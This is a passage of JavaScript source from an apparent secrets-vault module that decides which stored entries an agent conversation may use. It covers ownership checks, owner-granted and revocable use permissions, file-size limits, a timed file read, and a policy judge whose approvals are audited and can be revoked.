   *  of its own: never the caller's. A pending fork (`conv` null: it borrows its parent's id) is nobody yet. All of `refs` in ONE ask → (ref) => 'own' | '' (another's, or no agent's entry) |
   *  'unread' (that list cannot be asked just now: said of a name nothing stands under too, for whether something does is told to nobody) | 'unshown' (it may be the caller's, and the list does not
   *  show it: 主开发 r16643, a guess opens nothing). `rowFor` = the row a reference has, for the time its value was sealed (one that does not say: the first change counts, a fallback and no evidence) */
  function whoseOf(caller, refs, rowFor = rowOf) {
    const conv = caller ? (caller.conv !== undefined ? caller.conv : caller.conversationId) : null, out = new Map(), ask = [];
    for (const r of refs) {
      const id = VR.agentScopeOf(r);
      if (!id || out.has(r.entry)) continue;
      const own = VR.ownsAgentEntry(r, caller); out.set(r.entry, own ? 'own' : '');
      if (!own && conv && namesNow) { const row = rowFor(r); ask.push([r.entry, { id, at: sealedAt(row), kept: true, stands: !!row }]); }
    }
    SB.whoseNow(namesNow, [conv], ask.map(([, q]) => q)).forEach((whose, i) => out.set(ask[i][0], whose));   // the ask itself: src/server/stored-by.js, one for all that an agent stores (row B-f2ad)
    return (ref) => (VR.agentScopeOf(ref) && out.get(ref.entry)) || '';
  }
  /** …for a conversation that is not asking: whose the entry is by all its `keys` (GM.conversationKeysOf: its id, and `webui:` its session, whose name an entry it stored before it had an id carries) */
  function whoseFor(keys, ref, rowFor = rowOf) {
    const all = (keys || []).map((k) => whoseOf(/^webui:/.test(k) ? { scope: k.slice(6), conv: null } : { conversationId: k, conv: k }, [ref], rowFor)(ref));
    return ['own', 'unread', 'unshown'].find((x) => all.includes(x)) || '';
  }
  /** THE STANDING MEMBERS this caller holds (its run's, its list's, its requests' one ask): on an agent's entry that is not its own, what the owner shared alone (src/vault-use-grant.js sharedScope) */
  function heldOf(caller) {
    const uf = useFacts(caller) || {};
    return useGrants.heldBy({ ...uf, conversationKeys: [...new Set([caller.conversationId, ...(uf.conversationKeys || [])].filter(Boolean).map(String))] }, { shared: (id) => { const r = VI.parseRef(id); return !!(r && VR.agentScopeOf(r)) && whoseOf(caller, [r])(r) !== 'own'; } });
  }
  /** …and «what it may use» of its Session Properties, by the same rule (`facts.conversationKeys`: the conversation's own spellings) */
  function mayUseFor(facts = {}) {
    const its = (r) => whoseFor(facts.conversationKeys, r) === 'own';
    return useGrants ? useGrants.mayUseFor(facts, { shared: (id) => { const r = VI.parseRef(id); return !!(r && VR.agentScopeOf(r)) && !its(r); } }) : [];
  }
  /** …since when what stands there is the conversation's that stored it: a file the owner decrypts or replaces for it is sealed anew, and stays its own (the engine's `ownedAt`) */
  const sealedAt = (row) => Number(row && (row.ownedAt || row.createdAt)) || 0;
  /** …the refusal of one that is not the caller's: another conversation's, or not known just now, or not shown (neither said as another's) */
  const notOwnCode = (whose) => (whose === 'unread' ? 'owner_unread' : whose === 'unshown' ? 'owner_not_shown' : 'use_not_granted');
  /** …for the vault's other doors, of one entry: its refusal (where none stands there too: the same as of another's); null: it is the caller's own, or no agent's entry */
  function whyNotOwn(caller, ref) { const r = VR.parseRef(String(ref || '')), whose = VR.agentScopeOf(r) ? whoseOf(caller, [r])(r) : 'own'; return whose === 'own' ? null : notOwnCode(whose); }
  /** lane lg-vault-file (B-0830): a reference's FILE facts (the owner's keyfile:, an agent's put --file) | null — no DEK read. */
  const fileFactsOf = (ref) => (ref && ref.store === 'secrets' && typeof vault.fileOf === 'function' ? vault.fileOf(ref.entry) : null);
  /** The first reference of a FILE entry this run would use other than as a file (an env value, stdin, a template's
   *  $VAULT{…}, a command-line value) | null — the file goes to a run as a 0600 file, never as text (design q-058 §1 use ③). */
  /** 主开发 r4378: the FILE a run names that takes it past what a run carries (every file's bytes counted together; the largest
   *  named) | null — the facts only (names and sizes), no byte read */
  //  主开发 r4625 (1)(4): `isFileRef(r)` says which references are files HERE — at the verdict, a file the caller already has the
  //  use of (its facts); after the read, a reference whose value IS a file's bytes (then `sizeOf` is the bytes' own length)
  function fileTooLargeOf(spec, isFileRef = (r) => !!fileFactsOf(r), sizeOf = (r) => Number((fileFactsOf(r) || {}).size) || 0) {
    let total = 0, largest = null;
    for (const r of spec.refs) { if (!isFileRef(r)) continue; const ff = fileFactsOf(r) || {}, size = sizeOf(r); total += size; if (!largest || size > largest.size) largest = { ref: r.ref, name: ff.name || 'file', size, lines: Number.isInteger(ff.lines) ? ff.lines : null }; }
    return largest && total > VF.RUN_FILE_BYTES_MAX ? largest : null;
  }
  /** the two refusals' answers — the same at the verdict and after the read (主开发 r4625 (1): «refused by the same name») */
  const misuseAnswerOf = (ref) => ({ ref, use: `--file KEY=${ref} -- <command> … '$VAULT_FILE{KEY}'`, words: `${VF.WORDS.file_needs_file} — use: --file KEY=${ref} -- <command> … '$VAULT_FILE{KEY}' (the path of that file)` });   // the exact flag (主开发 00:58Z)
  const tooLargeAnswerOf = (x) => ({ ref: x.ref, file: x.name, lines: x.lines, size: x.size, figure: VF.RUN_FILE_BYTES_MAX, words: VF.tooLargeForARunWords(x.name, x.lines, x.size) });
  function fileMisuseOf(spec, isFileRef = (r) => !!fileFactsOf(r)) {
    const isFile = (x) => { const r = spec.refs.find((y) => y.ref === x); return !!(r && isFileRef(r)); };
    for (const e of spec.env) if (isFile(e.ref)) return e.ref;
    if (spec.stdin && isFile(spec.stdin)) return spec.stdin;
    for (const f of spec.files) if (f.template != null) for (const x of VR.scanRefs(f.text).refs) if (isFile(x.ref)) return x.ref;
    for (const a of spec.argv) for (const x of VR.scanRefs(a).refs) if (x.form !== 'file' && isFile(x.ref)) return x.ref;
    return null;
  }
  /** lane lg-vault-file: a FILE entry's BYTES come through the engine's ONE road (fileOpen — read off the main loop, the cure)
   *  — never the box value (its file key). → a promise of a Buffer; rejects with the engine's code (file_missing, …). */
  async function fileBytesOf(ref) {
    const r = await vault.fileOpen(ref.entry);
    if (!r || !r.ok) throw Object.assign(new Error((r && r.code) || 'file_unreadable'), { code: (r && r.code) || 'file_unreadable' });
    return r.bytes;
  }
  /** Round 3 (the cure's second read: a HUNG read on a network mount never gave the run's slot back, and a gone caller could not
   *  release it — four of them and the conversation answered too_many_runs until a restart): the read RACED against the caller's
   *  signal (`caller_gone` — nothing ran) and a bound (`fileReadMs`, 30 s ⇒ `file_unreadable`); bytes that arrive after either
   *  are zeroed. → a promise of a Buffer. */
  const fileBytesRaced = (ref, signal) => new Promise((resolve, reject) => {
    let over = false, t = null;
    const end = (f) => { if (over) return false; over = true; if (t != null) timers.clear(t); if (signal && typeof signal.removeEventListener === 'function') signal.removeEventListener('abort', gone); f(); return true; };
    const gone = () => end(() => reject(Object.assign(new Error('gone'), { code: 'caller_gone' })));
    if (signal && signal.aborted) { gone(); return; }
    if (signal && typeof signal.addEventListener === 'function') signal.addEventListener('abort', gone, { once: true });
    t = timers.set(() => end(() => reject(Object.assign(new Error('slow'), { code: 'file_unreadable' }))), fileReadMs);
    t?.unref?.();
    fileBytesOf(ref).then((b) => { if (!end(() => resolve(b)) && Buffer.isBuffer(b)) b.fill(0); }, (e) => end(() => reject(e)));
  });
  /** row B-0b6d (the owner: a user name is a kind of its own, never masked): an entry whose KIND is never masked — handed to the run
   *  as it is, never put in its masker, and no floor (the floor is masking's: a shorter value could not be masked). → boolean */
  const keptOf = (ref) => { try { const row = ref && ref.store === 'secrets' ? rowOf(ref) : null; return !!row && !VK.maskedOf(row.kind); } catch { return false; } };
  function valueOf(ref) {
    const src = sourceOf(ref.store);
    const v = src && typeof src.vaultReveal === 'function' ? src.vaultReveal(ref.entry, ref.field) : null;
    return typeof v === 'string' ? v : null;
  }

  /** r2 (MAJOR 3 — the acceptance: «Always (this command)» on the agent's OWN minted entry wrote a vault-use member the Vault
   *  window never drew, so the owner could neither see nor ✕ it and the next run passed with no card for ever; the base's
   *  host «Always» road wrote the same hidden member): A STANDING GRANT EXISTS ONLY WHERE THE OWNER CAN SEE AND REVOKE IT — an
   *  agent's own entry draws the members it holds (each chip its source and ✕). B-bc3b: and «Who may use it…» — the owner SHARES
   *  it with another conversation or a Task Group (给谁 / 除了, their hosts), the deliberate widening the owner's rule asks for
   *  (2026-10-26: what an agent stored is its own; others need it) — so the row carries its `use` with no member too (the door
   *  is drawn). → the row's `use` facts (as rowFacts' own) | null (no grant door). */
  /** row B-c902 (主开发 r16643 (C2)): WHAT ADMITS NOTHING IS NOT DRAWN AS HELD. On an agent's entry, a card's or a request's scope of a conversation the entry is not is said of a value of its own that
   *  stood here before; a Save keeps its writer, whatever end it gives it (vault-use-grants setRow), so it opens nothing either. Every answer that carries such a row says so: the Vault's own
   *  listing, a Save's landed row, and the row a refused Save is told (saveRow) */
  function idleMarked(p, ref, row) {
    if (!p) return p;
    const idle = (m) => m.kind === 'conversation' && (m.scopes || []).some((s) => !VUG.sharedScope(s)) && ['', 'unshown'].includes(whoseFor((useFacts({ conversationId: m.key }) || {}).conversationKeys || [m.key], ref, () => row));
    return { ...p, to: (p.to || []).map((m) => (idle(m) ? { ...m, scopes: m.scopes.map((s) => (VUG.sharedScope(s) ? s : { ...s, idle: true })) } : m)) };
  }
  function ownUseOf(row, ref) {
    if (!useGrants || !row) return null;
    try {
      const r = ref && VR.refFor(ref.store, ref.entry, ref.field), counts = typeof vault.useCounts === 'function' ? vault.useCounts() : {};
      const p = idleMarked(useGrants.publicFor(row.id, r ? counts[r.ref] : null), ref, row);
      if (!p) return null;
      return { ...p, own: true, entryHosts: [], used: counts.unread ? { unread: true } : r && counts[r.ref] ? { uses: counts[r.ref].uses, convs: counts[r.ref].convs } : { uses: 0, convs: 0 }, ref: r ? r.ref : null, policy: null, judge: 'off', approved: null };
    } catch { return null; }
  }
  /** The Vault window's fact for a row: may it be opened for runs, is it open. */
  function rowFacts(row) {
    const ref = row && VI.parseRef(row.id);
    if (VR.agentScopeOf(ref)) { const use = ownUseOf(row, ref); return { can: false, open: false, own: true, ...(use ? { use } : {}) }; }   // lane vault-agent-own: its conversation runs it by construction, another may not — no switch to show; r2 (MAJOR 3): its standing members ARE shown (chips + ✕)
    const c = classOf(ref, row);
    const d = c.runnable ? load() : null;
    // lane vault-use-grants: «谁可以用» — the entry's vault-use members (each its hosts, its end, its uses) — never on an agent's
    // own entry (only its conversation uses it: the door's `granted` rule)
    const grantable = !!(useGrants && c.runnable && c.cls !== 'agent-entry');
    let use = null;
    if (grantable) { try { const r = ref && VR.refFor(ref.store, ref.entry, ref.field); const counts = typeof vault.useCounts === 'function' ? vault.useCounts() : {}; use = { ...useGrants.publicFor(row.id, r ? counts[r.ref] : null), entryHosts: Array.isArray(row.hosts) ? row.hosts : [], used: counts.unread ? { unread: true } : r && counts[r.ref] ? { uses: counts[r.ref].uses, convs: counts[r.ref].convs } : { uses: 0, convs: 0 }, ref: r ? r.ref : null }; } catch { use = { unknown: true, to: [], except: [] }; } }   // lane vault-standing-request: `ref` — the row's «let the agent ask» hint names the reference
    // lane vault-use-grants round 7 (MAJOR item 2): when a PRESS opened the entry (`opened[id]`), every member it did NOT
    // resume carries `paused: <when the press opened it>` — the window greys that chip and offers an un-pause (↻). An OFF entry
    // is greyed whole (the entry-level `paused` below, no per-member ↻ — the fix there is the switch); an owner-opened entry
    // has none paused. The window and the judge read the SAME `opened` fact (`memberUsable`), so they cannot disagree.
    if (use && !use.unknown && Array.isArray(use.to)) { const op = (d && d.opened && d.opened[row.id]) || null; const onP = !!(c.runnable && d && !d.refused && d.runnable.has(row.id)); if (op && onP) use.to = use.to.map((m) => (m.grant && !(op.resumed && op.resumed[m.grant]) ? { ...m, paused: op.at || 1 } : m)); }   // r11: a member's grant id is `grant` (publicGrants)
    // lane vault-use-grants (R4): the entry's policy (the owner's words), whether the judge is on, what it approved since the boot
    if (use && !use.unknown) { const pol = d && d.policies && d.policies[row.id]; const ap = d && d.policyApproved && d.policyApproved[row.id]; let on = false; try { on = !!policyOn(); } catch { on = false; } use.policy = pol ? { text: pol.text, at: pol.at } : null; use.judge = on ? 'on' : 'off'; use.approved = ap ? { n: ap.n, lastAt: ap.lastAt } : null; }
    const onNow = !!(c.runnable && d && !d.refused && d.runnable.has(row.id));
    const hasGrant = !!(use && !use.unknown && Array.isArray(use.to) && use.to.length);   // round 4 (A7): an entry with a grant that is not switched ON is PAUSED (held) — one state, one note
    const hf = c.runnable && storeHeld ? { held: true, ...(HELD_CAUSE[storeHeld.code] ? { heldCause: HELD_CAUSE[storeHeld.code].cause } : {}) } : null;   // 主开发 r3255 (3): the window says the hold in place of a bare «paused»
    return { can: c.runnable, open: onNow, paused: !!(c.runnable && d && !onNow && (d.refused || (d.suspended && d.suspended.has(row.id)) || hasGrant)), ...(grantable ? { use } : {}), ...(hf || {}) };   // round 2 MAJOR: `paused` = turned OFF; round 3: or the whole store is refused; round 4 (A7): or a grant exists but the switch is not ON (the window greys the chips)
  }
  /** A PERSON's switch (src/routes/vault.js: people only; ON needs this page's 验证是你 window — `reauthed`). round 7 (MAJOR
   *  item 2): the model is INVERTED. An OFF ends any press-open session and holds EVERY member (it enumerates nothing, so a
   *  member added while OFF is held too). A MANUAL ON (the owner's own switch) opens it for EVERYONE — the owner's deliberate
   *  full restore (test ⑬) — by dropping the `opened` record. «Always» passes `keepPaused`: it opens the switch as a PRESS
   *  (an `opened` record), so only the members it then RESUMES are usable; the grants the owner paused stay paused. */
  function setRunnable({ id, on, reauthed = false, by = 'user', keepPaused = false, quietEvict = false, stamped = null } = {}) {
    const st = vaultState();
    if (st !== 'unlocked') return named(st === 'not_set_up' ? 'vault_not_set_up' : 'vault_locked');
    const o = ownerLoad(); if (o.held) return o.held;   // 主开发 r3147 (1): THE ONE DOOR — loaded, then the hold asked, before anything is taken back or touched
    const key = String(id || ''), ref = VI.parseRef(key);   // `<store>:<entry>#<field>` (src/vault-inventory.js — the row's id)
    if (!ref) return named('entry_unknown');
    const row = rowOf(ref);
    const c = classOf(ref, row);
    if (on && !c.runnable) return named('entry_has_its_own_door', { door: c.door, words: `${VR.WORDS.entry_has_its_own_door}: ${c.door}` });
    if (on && !row) return named('entry_unknown');
    if (on && !reauthed) return { ok: false, code: 'reveal_needs_password' };
    const d = o.d;
    const wasRun = d.runnable.has(key), wasSusp = d.suspended.has(key);
    if (!!on === wasRun && !on === wasSusp && !(on && !keepPaused && pressOpened(d, key))) { if (owes()) heard([key]); return { ok: true, id: key, open: wasRun, already: true }; }   // a MANUAL ON of a press-opened entry still runs (it converts it to owner-opened)
    const runnable = new Set(d.runnable), suspended = new Set(d.suspended);
    let opened = d.opened || {};
    // B-be21: the stamp is an ORDER that only moves forward — the later of the clock and one past the newest stamp kept, so a
    // backward clock step (an NTP correction, a suspended box) never makes the entry just toggled the OLDEST, and evicts it
    const tNewest = Object.values(d.touched || {}).reduce((m, v) => (Number(v) > m ? Number(v) : m), 0);
    const touched = { ...(d.touched || {}), [key]: Math.max(now(), tNewest + 1) };   // round 12 (MAJOR M3): stamp the LAST toggle (press ON, manual ON, OFF) for EVERY entry — never 0, so this entry is the NEWEST and keepNewest never evicts the one the owner just touched
    if (stamped) { const next = new Set([...d.runnable, key]), kept = new Set(keepNewest(next, touched, ENTRY_MAX)); stamped(touched[key], [...next].filter((k) => !kept.has(k))); }   // (a press's note names it, and what the cap turns off for it, in this very write: standOpen)
    if (on) {
      runnable.add(key); suspended.delete(key);
      if (keepPaused) { if (!opened[key]) opened = { ...opened, [key]: { at: now(), resumed: {} } }; }   // «Always»: a PRESS opens it — only the members it resumes are usable
      else if (opened[key]) { opened = { ...opened }; delete opened[key]; }   // a MANUAL ON opens it for EVERYONE — the owner's full restore
    } else {   // an explicit OFF holds EVERY member (round 7: it enumerates none — the inverted model needs no snapshot; a member added while OFF is held too)
      runnable.delete(key); suspended.add(key);
      if (opened[key]) { opened = { ...opened }; delete opened[key]; }
    }
    // OFF takes back every «always» and seen shape that names this entry (the review: an «always» outlived its switch)
    const always = on ? d.always : d.always.filter((a) => !a.entries.includes(key));
    if (!on && endsHold.held()) markGone(goneEntriesHeld, key);   // r3230's reader table: the held file's ends of it never come back at the lift
    if (!on) { for (const [p, e] of endedGrants) if (e.id === key && endedGrants.delete(p)) endsSave(); offAt.delete(key); offAt.set(key, now()); while (offAt.size > ENDED_MAX) offAt.delete(offAt.keys().next().value); }   // B-a14b: the owner's OFF is its own news (entry_not_runnable) — and an end of a grant given before it never speaks over it
    if (!on) for (const a of d.always) if (a.entries.includes(key)) grantEnded(a, 'revoked');   // r6: each «always» record says «revoked»
    if (!on) for (const [pair, lp] of [...lateOnce]) if (lp && (lp.entries || []).includes(key)) lateOnce.delete(pair);   // B-a14b follow (its read): a late «allow once» pass naming the entry is taken back too — never outliving its switch (as forgetEntry takes its passes back; an open late card stays the owner's own to answer)
    if (!on) { for (const [p, x] of shortAlways) if (x.entries.includes(key)) { shortAlways.delete(p); grantEnded(x, 'revoked'); } for (const [p, x] of seen) if (x.entries.includes(key)) seen.delete(p); for (const [p, x] of grants) if (x.entries.includes(key)) { grants.delete(p); grantEnded(x, 'revoked'); } }   // + the grants (lane vault-manual-and-lock: OFF = closed for every conversation; r6: each grant's record says «revoked»)
    const r = save({ runnable, suspended, always, opened, touched });
    if (!r.ok) return r;
    heard([key]);
    audit('vault-run-switch', { by: String(by).slice(0, 40), store: ref.store, entry: ref.entry, field: ref.field, open: !!on });
    if (r.evicted && r.evicted.length && !quietEvict) { offNews.push({ seq: way.seq, ids: r.evicted }); offSaid(); }   // (told once it is on the disk: row B-574d) B-be21: a press files its notice only once it holds (standOpen); round 12 (MAJOR M3): the cap turned some OTHER entry OFF to keep this one — tell the owner (never silent), and the answer below reads the truth AFTER the trim
    try { vault.contentsChanged && vault.contentsChanged('switch'); } catch { }   // lane vault-use-grants: every open Vault window shows the switch
    return { ok: true, id: key, open: !!(db && db.runnable.has(key)), ...(r.evicted && r.evicted.length ? { evicted: r.evicted } : {}) };   // round 12 (MAJOR M3): the TRUTH after the trim — `db` is the trimmed memory store, so `open` is never a false success for an entry the cap dropped (r11 answered `!!on` though the just-toggled entry was evicted)
  }
  /** A PERSON's per-member «un-pause» (round 7, item 2): a grant paused under a press-opened entry is RESUMED — a WIDENING, so
   *  it needs this page's 验证是你 window (`reauthed`). The OTHER paused members stay paused. (A no-op on an owner-opened or OFF
   *  entry: there is no press session to resume into.) */
  function resumeGrant({ id, principal, reauthed = false, by = 'user' } = {}) {
    const st = vaultState();
    if (st !== 'unlocked') return named(st === 'not_set_up' ? 'vault_not_set_up' : 'vault_locked');
    { const o = ownerLoad(); if (o.held) return o.held; }   // 主开发 r3147 (1): THE ONE DOOR
    const key = String(id || ''), ref = VI.parseRef(key);
    if (!ref) return named('entry_unknown');
    if (!reauthed) return { ok: false, code: 'reveal_needs_password' };
    const gid = VUG.grantIdOf(key, String(principal || ''));
    const r = resumeMember(key, gid);
    if (!r.ok) return r;
    if (r.resumed) { audit('vault-run-resume', { by: String(by).slice(0, 40), store: ref.store, entry: ref.entry, field: ref.field, grant: gid }); try { vault.contentsChanged && vault.contentsChanged('resume'); } catch { } }
    return { ok: true, id: key, resumed: r.resumed };
  }
  // ── THE POLICY (lane vault-use-grants R4) ── approvals persist in the marked store as `policyApproved` (round 2 MAJOR:
  // a Revoke survives a restart; the row's «approved N×» survives); entry id → { n, lastAt, items: [todoId], shapes: [{conv, key}] }.
  /** A PERSON's door: the entry's policy (one paragraph, ≤ VAULT_POLICY_MAX). Setting one lets the judge approve uses — a
   *  widening — so it needs this page's 验证是你 window (`reauthed`); clearing it is a click. */
  function setPolicy({ id, text = '', reauthed = false, by = 'user' } = {}) {
    const st = vaultState();
    if (st !== 'unlocked') return named(st === 'not_set_up' ? 'vault_not_set_up' : 'vault_locked');
    const o = ownerLoad(); if (o.held) return o.held;   // 主开发 r3147 (1): THE ONE DOOR
    const key = String(id || ''), ref = VI.parseRef(key);
    if (!ref) return named('entry_unknown');
    const row = rowOf(ref), c = classOf(ref, row);
    if (!row) return named('entry_unknown');
    if (!c.runnable || c.cls === 'agent-entry') return named('entry_has_its_own_door', { door: c.door || 'its own conversation only', words: `${VR.WORDS.entry_has_its_own_door}: ${c.door || 'its own conversation only'}` });
    const t = DM.vaultPolicyText(text);
    if (t && !reauthed) return { ok: false, code: 'reveal_needs_password' };
    const d = o.d;
    const policies = { ...d.policies };
    if (t) policies[key] = { text: t, at: now(), by: String(by).slice(0, 40) }; else delete policies[key];
    const r = save({ runnable: d.runnable, always: d.always, policies });
    if (!r.ok) return r;
    heard([key]);
    audit('vault-run-policy', { by: String(by).slice(0, 40), store: ref.store, entry: ref.entry, field: ref.field, set: !!t, chars: t.length });   // the owner's words stay in the store, not the audit
    try { vault.contentsChanged && vault.contentsChanged('policy'); } catch { }
    return { ok: true, id: key, policy: t || null };
  }
  /** A PERSON's 「Revoke」 (a click — a narrowing): every command the judge approved for this entry asks again next time (the
   *  conversation × shape pairs go into the marked store); the For-you records of those approvals are closed. */
  function revokeApprovals({ id, by = 'user' } = {}) {
    if (vaultState() !== 'unlocked') return named('vault_locked');
    const o = ownerLoad(); if (o.held) return o.held;   // 主开发 r3147 (1): THE ONE DOOR — never «done, 0» over approvals the unread file still holds
    const key = String(id || ''), d = o.d, ap = d && d.policyApproved ? d.policyApproved[key] : null;
    if (!ap) { if (owes()) heard([key]); return { ok: true, revoked: 0 }; }
    // round 3 (MAJOR item 3): a Revoke is the owner's word over the whole SHAPE (not the exact command) — so EVERY variant of
    // a revoked shape draws the card. The revoke list keys on the coarse shape key (`x.shape`, the one recordApproval stored),
    // deduped, newest-kept; a per-command memo stays exact.
    // row B-0b2c: with both its times, from the first approval on: an id may have gone on to another conversation before that one, between the two, and may after
    const want = new Map(), has = new Set(d.policyRevoked.map((x) => `${x.conv}\n${x.key}\n${x.from}`));
    for (const x of ap.shapes) { const k = `${x.conv}\n${x.shape || x.key}`, was = want.get(k), from = Number(x.at) || 0; want.set(k, { conv: x.conv, key: x.shape || x.key, from: was ? Math.min(was.from, from) : from, at: now() }); }
    const policyRevoked = [...d.policyRevoked, ...[...want.values()].filter((x) => !has.has(`${x.conv}\n${x.key}\n${x.from}`))].slice(-512);
    const policyApproved = { ...d.policyApproved }; delete policyApproved[key];
    const r = save({ runnable: d.runnable, always: d.always, policyRevoked, policyApproved });
    if (!r.ok) return r;
    heard([key], { takes: true });
    revokesNow();
    if (userTodos) for (const tid of ap.items) { try { const it = userTodos.get?.(tid); if (it && it.status === 'open') userTodos.setStatus(tid, 'done', 'vault'); } catch { } }
    audit('vault-run-policy-revoked', { by: String(by).slice(0, 40), entry: key, shapes: ap.shapes.length });
    try { vault.contentsChanged && vault.contentsChanged('policy'); } catch { }
    return { ok: true, revoked: ap.shapes.length };
  }
  /** The EXACT facts the judge is shown for ONE run (the rendered card — program, every argument verbatim, the hosts it
   *  contacts, each template in full, the purpose, the entry). The memo and the Revoke are keyed on THESE, never the coarse
   *  shape (round 2 MAJOR: an approved read-only GET must not green-light a DELETE of the same shape). */
  function policyPartsOf(spec, shape, refs, cwd = '') {
    const rows = refs.map((r) => rowOf(r)), dst = VR.destinationsOf(shape);
    return {
      command: `${cmdText(spec.argv)}\n(the secret${refs.length > 1 ? 's' : ''} ${refs.map((r) => r.ref).join(', ')} given as ${spec.injection.join(', ')} — a reference, never the value)`, program: String(spec.tool || ''), hosts: dst.hosts.length ? dst.hosts.join(', ') : 'unknown — the tool names none',
      templates: spec.files.filter((f) => f.template != null).map((f) => `${f.name} (@${f.template}):\n${String(f.text)}`).join('\n\n'),
      purpose: rows.map((x) => (x && x.detail) || '').filter(Boolean).join(' · ') || 'not said', entry: rows.map((x, i) => (x && x.label) || refs[i].ref).join(', '),
      env: (spec.plainEnv || []).map((e) => `${e.name}=${e.value}`).sort().join(' ') || 'none', folder: String(cwd || ''),   // round 3 (MAJOR item 6): the judge and the key carry EVERY fact the card shows — an added SSLKEYLOGFILE= / CURL_CA_BUNDLE= env, or another folder, is a DIFFERENT judgment
    };
  }
  /** The memo / Revoke key = a digest of the exact facts shown PLUS the policy text — a different method, path, template byte,
   *  env var, folder or policy ⇒ a different key ⇒ a fresh judgment (never a memo hit). */
  const judgedKeyOf = (parts, policyText) => crypto.createHash('sha256').update(JSON.stringify([parts.command, parts.program, parts.hosts, parts.templates, parts.purpose, parts.entry, parts.env, parts.folder, String(policyText || '')])).digest('hex').slice(0, 32);
  /** Ask the judge about ONE run with the CARD's facts (never a value). → { approve, p?, line? } — `line` = what the card says.
   *  round 3 (MAJOR item 6): memo is ALWAYS null to the engine — the door's OWN marked `policyApproved` is the sole memo, so a
   *  forged row in the unmarked data/decision-memo.json can never approve a run, and a memo is honoured only with a live judge. */
  async function judgePolicy({ caller, parts, policies, stands }) {
    let res = null;
    try { res = await policyJudge(parts, { policy: policies.join(' / '), memo: null, stands }); }
    catch (e) { return { approve: false, line: `The policy judge could not be asked (${String((e && e.message) || e).slice(0, 80)}) — so this card asks you.` }; }
    if (res && res.why === DM.RECORD_GONE) return { approve: false, line: null };   // it was not asked, for the run is no longer one to ask about: the caller says what stands now
    if (!res || !res.ok) return { approve: false, line: `The policy judge could not be asked (${String((res && (res.why || res.code)) || 'unavailable').slice(0, 80)}) — so this card asks you.` };
    const a = Array.isArray(res.answers) ? res.answers[0] : null;
    const p = a && !a.refused && typeof a.probability === 'number' ? a.probability : null;
    if (p === null) return { approve: false, line: 'The policy judge gave no answer — so this card asks you.' };
    if (p >= DM.VAULT_POLICY_THRESHOLD) return { approve: true, p };
    return { approve: false, p, line: `The policy judge did not find it inside your policy (${p.toFixed(2)} < ${DM.VAULT_POLICY_THRESHOLD}) — so this card asks you.` };
  }
  /** THE RECORD of an approval: ONE For-you item (its door opens the entry's row — 「Revoke」 there) + the row's line. The
   *  approval is persisted in the marked store (round 2 MAJOR: the Revoke survives a restart); the record names the policy
   *  that matched and the judge's probability, every line keyed for zh/ja (round 2 MINOR: {why} had no translation). */
  function recordApproval({ caller, spec, refs, p, key, shapeKey = '', policy = '' }) {
    const who = String(caller.name || caller.sessionKey || caller.conversationId).slice(0, 80);
    const at = now(), hhmm = new Date(at).toTimeString().slice(0, 5);
    const d = load(); if (!d || d.refused) return;
    const policyApproved = { ...d.policyApproved };
    for (const r of refs) {
      const ap = { n: 0, lastAt: 0, items: [], shapes: [], ...(policyApproved[r.id] || {}) };
      ap.n++; ap.lastAt = at;
      if (!ap.shapes.some((x) => x.conv === caller.conversationId && x.key === key)) ap.shapes.push({ conv: caller.conversationId, key, shape: String(shapeKey || ''), at });
      if (ap.shapes.length > 256) ap.shapes = ap.shapes.slice(-256);   // round 3 (MAJOR item 2): drop the OLDEST at the WRITE — the same bound the reader keeps, so the mark never breaks
      if (ap.items.length > 256) ap.items = ap.items.slice(-256);
      policyApproved[r.id] = ap;
    }
    const head = cmdText(spec.argv).slice(0, 200), pstr = typeof p === 'number' ? p.toFixed(2) : '—';
    const lines = [
      { key: 'Approved by the policy judge · {time} · inside your policy ({p})', params: { time: hhmm, p: pstr } },
      { key: 'The command: {cmd}', params: { cmd: head } },
      { key: 'Your policy: {policy}', params: { policy: String(policy || '').slice(0, 300) } },
      { key: 'Open the entry in the Vault window to see its policy — its Revoke makes this command ask you again next time.' },
    ];
    let tid = null;
    if (userTodos) {
      try {
        const it = userTodos.add(caller.sessionKey || 'vault', {
          origin: 'vault', kind: 'notice', urgency: 'normal', by: 'agent', sessionName: who,
          text: `${who}: a command with a stored secret was approved by the policy judge`,
          detail: lines.map((l) => l.key.replace(/\{(\w+)\}/g, (m, k) => (l.params && l.params[k] != null ? String(l.params[k]) : m))).join('\n'),
          i18n: { text: { key: '{who}: a command with a stored secret was approved by the policy judge', params: { who } }, detail: lines },
          action: { type: 'vault-policy-approved', entry: refs[0].entry, id: refs[0].id },   // the door opens the entry's row (its Revoke)
        });
        tid = it && it.id;
      } catch (e) { log(`${caller.conversationId || caller.sessionKey || 'a conversation'}: the policy judge's approval could not be filed in For you: ${e.message}`); }
    }
    if (tid) for (const r of refs) if (!policyApproved[r.id].items.includes(tid)) policyApproved[r.id].items.push(tid);
    save({ runnable: d.runnable, always: d.always, policyApproved });
  }
  /** lane vault-entry-description: a row's NAME and DESCRIPTION as an agent reads them — each one piece of the peer-text belt
   *  (src/vault-paste.js agentEntryWords); a description the owner wrote before the rule (`noteShared` false) stays the owner's. */
  const wordsOfRow = (row) => PW.agentEntryWords({ label: row && row.label, note: PW.sharedNoteOf(row) });   // r3: THE guarded accessor
  /** What THIS caller may reference (vibespace-vault list): the opened rows — a reference, a label, a kind; never a value —
   *  and (lane vault-manual-and-lock) the entries a grant opened for THIS conversation (`by: 'grant'`, its purpose and end). */
  function runnableFor(caller = {}) {
    caller = itself(caller);
    const st = vaultState();
    if (st !== 'unlocked') return named(st === 'not_set_up' ? 'vault_not_set_up' : 'vault_locked');
    const d = load(), out = [], scope = scopeOf(caller);
    const ids = new Set(d.runnable);
    if (scope) for (const g of grants.values()) if (g.conv === scope && g.until > now()) ids.add(g.entries[0]);
    // lane vault-use-grants: the entries a STANDING approval lets this conversation use (its hosts — the agent reads where it may go)
    const held = new Map();
    if (useGrants && caller.conversationId) { try { for (const h of heldOf(caller)) { held.set(h.id, h); ids.add(h.id); } } catch { /* unreadable: none */ } }
    const refused = !!(d && d.refused);
    const sec = sourceOf('secrets'), agents = new Map();   // lane vault-agent-own: + the agent entries THIS caller made (runnable by construction)
    try { for (const raw of (sec && sec.vaultRows()) || []) { const row = VI.rowOf('secrets', raw), ref = row && VI.parseRef(row.id); if (ref && VR.agentScopeOf(ref)) agents.set(ref.entry, { row, ref }); } } catch { agents.clear(); /* a source that fails lists nothing of its own */ }
    const whose = whoseOf(caller, [...agents.values()].map((x) => x.ref), (r) => agents.get(r.entry).row), owns = (ref) => whose(ref) === 'own';   // row B-c902: asked once, for all of them
